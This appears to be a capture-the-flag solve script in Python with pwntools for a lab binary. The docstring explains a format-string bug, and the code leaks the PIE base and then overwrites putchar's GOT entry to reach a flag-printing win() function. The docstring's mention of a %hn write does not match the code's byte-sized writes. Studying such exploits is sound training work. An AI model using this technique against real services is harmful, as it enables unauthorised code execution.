#!/usr/bin/env python3
"""
Operation Chimera — Payload (vLAB)
Target: <TARGET_IP>:1341 (service), binary at /opt/payload/payload via SSH.

Bug: main() does `printf(buf)` directly on the user-controlled directive
buffer, with no format string of its own — classic format-string
vulnerability. It accepts up to 8 directives per connection, each one
triggering one vulnerable printf(buf) call.

There's an unreachable win() that fopen()s /root/flag.txt, fgets() it, and
printf()s it — no arguments/preconditions needed, just get called.

checksec shows "No RELRO" (no PT_GNU_RELRO segment despite the DT_FLAGS
BIND_NOW tag), so the GOT is writable. win() starts with endbr64, so CET/IBT
won't fault on an indirect call landing there.

Exploit, using exactly 2 of the 8 available directives:
  1. %45$p -> leaks `pie_base + 0x13b1` (a saved pointer to main()) off the
     stack, giving us the PIE base.
  2. A %hn format-string write (built with pwntools fmtstr_payload, arg
     offset 8 -- our own buffer's first qword IS vararg position #8 for
     this call) overwrites *putchar*'s GOT entry with win()'s runtime
     address. (Not printf's GOT: win() itself calls printf/fflush
     internally, so hijacking printf's slot makes win() call itself
     forever -- confirmed by a local test crashing with tens of thousands
     of recursive win() stack frames. putchar is called by main right
     after the vulnerable printf(), but never from inside win(), so there's
     no recursion.) main's very next instruction after our format-string
     call is `call putchar@plt`, which now resolves through the patched
     GOT straight into win(), reading and printing the flag -- no 3rd
     directive needed.

Usage: python3 solve.py <target_ip> [port] [--local ./payload]
"""
import re
import sys
from pwn import *

context.clear(arch="amd64")
context.log_level = "info"


def main():
    args = sys.argv[1:]
    local_bin = None
    if "--local" in args:
        i = args.index("--local")
        local_bin = args[i + 1]
        del args[i:i + 2]

    target_ip = args[0] if args else "172.17.2.20"
    port = int(args[1]) if len(args) > 1 else 1341

    elf_path = local_bin or "./payload"
    e = ELF(elf_path, checksec=False)
    putchar_got = e.got["putchar"]
    win_off = e.symbols["win"]
    main_off = e.symbols["main"]

    if local_bin:
        io = process(local_bin)
    else:
        io = remote(target_ip, port)

    def send_directive(data: bytes):
        io.sendline(data)

    # --- Step 1: leak PIE base via the saved &main pointer on the stack ---
    send_directive(b"%45$p")
    io.recvuntil(b"directive[0]> ")
    line = io.recvline().strip()
    leaked = int(line, 16)
    pie_base = leaked - main_off
    win_addr = pie_base + win_off
    got_addr = pie_base + putchar_got
    log.info(f"leaked &main  = {hex(leaked)}")
    log.info(f"pie base      = {hex(pie_base)}")
    log.info(f"win()         = {hex(win_addr)}")
    log.info(f"putchar@got   = {hex(got_addr)}")

    # --- Step 2: format-string write -> putchar's GOT entry = win() ---
    # main's own `call putchar@plt` right after this printf() call will
    # land on win() as soon as this call returns -- no 3rd directive needed.
    payload = fmtstr_payload(8, {got_addr: win_addr}, numbwritten=0, write_size="byte")
    log.info(f"write payload ({len(payload)} bytes): {payload!r}")
    send_directive(payload)

    out = io.recvall(timeout=5).decode(errors="replace")
    print(out)
    m = re.search(r"vLAB\{[^}]+\}", out)
    if m:
        print(f"[+] FLAG: {m.group(0)}")
    else:
        print("[-] flag pattern not found in output above")


if __name__ == "__main__":
    main()
